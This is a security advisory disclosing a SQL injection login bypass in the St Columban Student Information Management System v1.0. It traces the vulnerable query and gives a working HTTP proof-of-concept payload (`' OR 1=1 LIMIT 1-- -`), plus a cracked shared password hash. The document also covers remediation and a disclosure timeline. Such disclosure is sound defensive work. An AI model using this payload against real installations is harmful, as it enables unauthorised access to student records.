# SQL Injection → Admin Authentication Bypass — itsourcecode St Columban SIMS v1.0

| | |
|---|---|
| **Product** | St Columban Student Information Management System |
| **Version** | v1.0 |
| **Vendor** | [itsourcecode.com](https://itsourcecode.com/free-projects/php-project/st-columban-student-information-management-system/) |
| **Vulnerability type** | CWE-89: Improper Neutralization of Special Elements used in an SQL Command |
| **Severity** | Critical — CVSS 3.1: 9.8 (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| **Affected component** | `/admin/login.php` (POST parameter `uname`) |
| **Researcher** | [ch4os4](https://github.com/ch4os4) |
| **Status** | Reproduced on vendor source, 2026-08-09 — disclosure pending |

## Summary

The admin login handler inserts the `uname` POST parameter into a SQL query with
no sanitization. Because the password predicate can be commented out from within
the injected username, a remote **unauthenticated** attacker can log in as any
account — including the seeded Administrator — gaining full control of the
application and all student records.

## Root Cause (source → sink)

1. `admin/login.php:50` — `$uname = trim($_POST['uname']);` — trim only, no escaping.
2. `admin/login.php:53` — the password is SHA1-hashed before the query, so the
   injection must live in `uname` and neutralize the password predicate.
3. `includes/member.php:35` — the sink:

```php
$mydb->setQuery("SELECT * FROM `useraccounts` WHERE `ACCOUNT_USERNAME`='" . $email . "' and `ACCOUNT_PASSWORD`='" . $h_upass ."' LIMIT 1");
```

executed via `Database::executeQuery()` → `mysql_query()` (`includes/database.php:45`).
The codebase's only escaper (`escape_value()`) is never invoked on this path.
4. `includes/member.php:38` requires the query to return exactly one row — an
   injected `LIMIT 1` satisfies that check.

## Proof of Concept

```http
POST /columbans/admin/login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

btnlogin=Login&uname='+OR+1=1+LIMIT+1--+ -&pass=x
```

Resulting query:

```sql
SELECT * FROM `useraccounts` WHERE `ACCOUNT_USERNAME`='' OR 1=1 LIMIT 1-- -' and `ACCOUNT_PASSWORD`='…' LIMIT 1
```

The session is populated with the first row of `useraccounts` — the seeded
Administrator (`ACCOUNT_ID=1`). A targeted variant also works:
`' OR ACCOUNT_TYPE='Administrator' LIMIT 1-- -`.

## Evidence (live reproduction, Docker `php:5.6-apache` + `mysql:5.7`)

| Step | Transcript | Result |
|------|-----------|--------|
| Baseline: valid username + wrong password | [1-baseline-wrong-password.txt](evidence/1-baseline-wrong-password.txt) | Rejected — "Username or Password Not Registered" |
| Attack: SQLi in `uname` | [2-sqli-auth-bypass.txt](evidence/2-sqli-auth-bypass.txt) | Login success branch; session cookie issued; no failure alert |
| Follow session into dashboard | [3-admin-dashboard.txt](evidence/3-admin-dashboard.txt) | Authenticated as **Janno Palacios / Administrator** (lines 226-228) |

Browser-level proof — headless Chrome executing the real attack chain
(driver page: [`repro/attack-poc.html`](repro/attack-poc.html), auto-submits the
SQLi login form):

| Before — login page | After — SQLi POST → authenticated dashboard |
|---|---|
| ![Login page](evidence/4-login-page.png) | ![Authenticated as Administrator](evidence/5-authenticated-admin-dashboard.png) |

The post-attack dashboard shows the session identity **Janno Palacios /
Administrator** with the admin-only menu (Entry / Class / Settings). No password
was ever supplied — the injected `uname` created the session.

Environment & steps: [repro/README.md](repro/README.md). Era-appropriate stack
is required — the app uses the `ext/mysql` API removed in PHP 7.0.

## Additional observation: weak credential storage

The shipped database dump (`columbandb.sql:648-656`) stores **unsalted SHA1**
password hashes, and 6 of 8 seeded accounts share
`7110eda4d09e062aa5e4a390b0a572ac0d2c0220` = `sha1("1234")` (cracked offline in
seconds — CWE-916 / CWE-521). Any authentication bypass therefore also yields
long-lived, reused credentials.

## Impact

Full administrative compromise without any credentials: read/modify all student
records and grades, create or reset accounts. (Related unauthenticated vectors
from the same audit — missing authorization on `admin/modules/user/controller.php`,
UNION-based SQLi in `studentsubject.php` — are documented in the
[research log](../../../research-log/2026-08-09-st-columban-target-selection-and-audit.md)
and reported separately.)

## Remediation

- Use prepared statements (mysqli/PDO) for every query; never interpolate
  request data into SQL.
- Migrate off the removed `ext/mysql` API (requires PHP ≤ 5.6 — itself
  unsupported).
- Replace unsalted SHA1 with `password_hash()` / `password_verify()`.

## Disclosure Timeline

| Date | Event |
|------|-------|
| 2026-08-09 | Discovered during source code audit; statically traced source→sink |
| 2026-08-09 | Reproduced end-to-end on local Docker stack (transcripts in `evidence/`) |
| 2026-08-10 | Submitted to VulDB — [submission #919813](https://vuldb.com/submit/919813); CVE ID requested (moderation ETA ~6 weeks per VulDB queue notice) |
| 2026-08-10 | Vendor notification skipped (researcher decision) — vendor is a free-courseware blog with no security contact; VulDB moderation coordinates vendor contact for this class |

## References

- Vendor product page: <https://itsourcecode.com/free-projects/php-project/st-columban-student-information-management-system/>
- Research log: [2026-08-09 target selection & static audit](../../../research-log/2026-08-09-st-columban-target-selection-and-audit.md)
